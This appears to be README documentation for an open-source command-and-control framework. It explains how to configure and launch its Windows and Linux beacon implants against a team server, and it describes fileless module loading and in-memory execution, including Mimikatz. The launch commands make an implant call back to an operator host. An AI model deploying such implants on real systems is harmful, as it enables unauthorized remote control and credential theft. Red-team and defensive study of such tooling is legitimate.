# Beacon Configuration

The beacon configuration is set in beacon/beacon/BeaconConfig.json and requires recompilation to be applied. It is composed of the HTTP/HTTPS configuration (ListenerHttpConfig/ListenerHttpsConfig). For these settings to work, they need to match the TeamServer settings. Additionally, the ModulesConfig is related to the modules that are loaded during the execution of the beacon.


# Windows Beacon

Windows Beacons and command modules are compiled separately in another [project](https://github.com/maxDcb/C2Implant), but a compiled version is provided in WindowsBeacons  and WindowsModules to be able to use it directly.

![image](https://github.com/user-attachments/assets/74474986-f5d1-45d6-8c4f-f1ec8f079aba)

To launch a beacon available in WindowsBeacons use the following syntax on a windows machine:  

```
.\BeaconHttp.exe IP_TEAMSERVER PORT_LISTENER http/https
.\BeaconHttp.exe 10.10.52.5 8443 https
.\BeaconHttp.exe 10.10.52.5 80 http
.\BeaconTcp.exe 10.10.52.5 4444
```

When the Beacon is started and connect to the TeamServer, a new session is started from where you can interact with the Beacon:

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/NewSession.png?raw=true)

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/SessionInteract.png?raw=true)

Windows beacon uses primarily windows API and start with no module loaded. Modules are loaded at runtime using "MemoryModule" project to load DLL sent by the TeamServer to the beacon.  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/loadModule.png?raw=true)

AssemblyExec & Inject, that use Donut project, make it possible to launch EXE, DLL, managed or unmanaged directly from memory on the remote host.

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/AssemblyExecMimikatz.png?raw=true)

# Linux Beacon

Linux Beacons and command modules are compiled separately in another [project](https://github.com/maxDcb/C2LinuxImplant), but a compiled version is provided in LinuxBeacons and LinuxModules to be able to use it directly. It try to work in a similar fashion as the windows version.

![image](https://github.com/user-attachments/assets/1263f421-f1ac-4997-88d3-1a1ee3dd9d60)

Linux beacon start with no module loaded. Modules are loaded at runtime using "dlopen" to load SO sent by the TeamServer to the beacon, the library are not written to disk but are loaded directly from memory.

To launch a beacon available in LinuxBeacons use the following syntax on a Linux machine: 

```
./BeaconHttp IP_TEAMSERVER PORT_LISTENER http/https
./BeaconHttp 10.10.52.5 8443 https
./BeaconHttp 10.10.52.5 80 http
./BeaconTcp 10.10.52.5 4444
```

## Caveat

The binary are not statically linked with std so it could fail to start.

![image](https://github.com/user-attachments/assets/b4ed975c-fd4f-450f-bf71-c6f58594d79d)

